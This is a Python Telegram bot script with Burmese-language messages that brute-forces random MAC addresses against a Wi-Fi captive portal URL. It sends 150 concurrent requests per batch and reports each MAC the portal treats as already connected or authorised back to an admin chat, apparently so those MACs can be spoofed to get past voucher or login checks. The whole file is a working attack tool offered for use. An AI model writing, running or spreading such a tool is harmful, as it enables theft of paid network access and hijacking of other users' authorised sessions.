import asyncio, aiohttp, random, re, os
from telebot.async_telebot import AsyncTeleBot

bot   = AsyncTeleBot(os.environ["BOT_TOKEN"])
ADMIN = int(os.environ["ADMIN_ID"])
tasks = {}   # chat_id -> {task, stop}
urls  = {}   # chat_id -> portal_url

def rand_mac(): return ':'.join(f'{random.randint(0,255):02x}' for _ in range(6))
def set_mac(url, m): return re.sub(r'(?<=mac=)[^&]+', m, url)

async def check(session, url, mac):
    try:
        async with session.get(set_mac(url, mac), allow_redirects=True,
                               timeout=aiohttp.ClientTimeout(total=8)) as r:
            if r.status == 403: return None
            t  = (await r.text(errors='ignore')).lower()
            fu = str(r.url)
            if 'connecting' in t or 'connected' in t or '/api/auth/station' in fu: return mac
            if r.status == 200 and 'login' not in t and 'voucher' not in t: return mac
    except: pass
    return None

async def scan(chat_id, url, mid):
    found, checked, t0 = [], 0, asyncio.get_event_loop().time()
    sem = asyncio.Semaphore(150)
    async def _c(s, m):
        async with sem: return await check(s, url, m)
    try:
        conn = aiohttp.TCPConnector(limit=150, ssl=False)
        async with aiohttp.ClientSession(connector=conn, connector_owner=True,
                                         timeout=aiohttp.ClientTimeout(total=8)) as s:
            n = 0
            while tasks.get(chat_id) and not tasks[chat_id].get("stop"):
                rs = await asyncio.gather(*[_c(s, rand_mac()) for _ in range(150)], return_exceptions=True)
                await asyncio.sleep(0.05)
                for r in rs:
                    if isinstance(r, str):
                        found.append(r)
                        await bot.send_message(chat_id, f"✅ MAC: `{r}`", parse_mode="Markdown")
                checked += 150; n += 1
                if n % 5 == 1:
                    el = asyncio.get_event_loop().time() - t0
                    try: await bot.edit_message_text(
                        f"🔍 {checked/el*60:,.0f}/min | Checked:{checked:,} | Found:{len(found)}\n/macstop",
                        chat_id, mid)
                    except: pass
    except asyncio.CancelledError: pass
    except Exception as e:
        await bot.send_message(chat_id, f"❌ `{type(e).__name__}: {e}`", parse_mode="Markdown")
    finally:
        tasks.pop(chat_id, None)
        el = asyncio.get_event_loop().time() - t0
        txt = f"🏁 Checked:{checked:,} Found:{len(found)} Time:{int(el//60)}m{int(el%60)}s"
        if found: txt += "\n" + "\n".join(f"`{m}`" for m in found)
        try: await bot.edit_message_text(txt, chat_id, mid, parse_mode="Markdown")
        except: await bot.send_message(chat_id, txt, parse_mode="Markdown")

@bot.message_handler(commands=['seturl'])
async def cmd_seturl(msg):
    if msg.chat.id != ADMIN: return
    p = msg.text.split(None, 1)
    if len(p) < 2 or 'mac=' not in p[1]: await bot.reply_to(msg, "❌ mac= မပါ"); return
    urls[msg.chat.id] = p[1].strip()
    await bot.reply_to(msg, "✅ URL ok — /macscan")

@bot.message_handler(commands=['macscan'])
async def cmd_macscan(msg):
    if msg.chat.id != ADMIN: return
    if msg.chat.id in tasks: await bot.reply_to(msg, "⚠️ ရှာနေဆဲ — /macstop"); return
    if msg.chat.id not in urls: await bot.reply_to(msg, "❌ /seturl ဦးထည့်"); return
    m = await bot.reply_to(msg, "🔍 စတင်ပါပြီ...")
    t = asyncio.create_task(scan(msg.chat.id, urls[msg.chat.id], m.message_id))
    tasks[msg.chat.id] = {"task": t, "stop": False}

@bot.message_handler(commands=['macstop'])
async def cmd_macstop(msg):
    if msg.chat.id != ADMIN: return
    st = tasks.get(msg.chat.id)
    if not st: await bot.reply_to(msg, "⚠️ မလည်နေ"); return
    st["stop"] = True; st["task"].cancel(); tasks.pop(msg.chat.id, None)
    await bot.reply_to(msg, "🛑 ရပ်ပြီ")

@bot.message_handler(commands=['start','help'])
async def cmd_help(msg):
    await bot.reply_to(msg, "/seturl <url>\n/macscan\n/macstop")

asyncio.run(bot.polling(non_stop=True, interval=1, timeout=20))
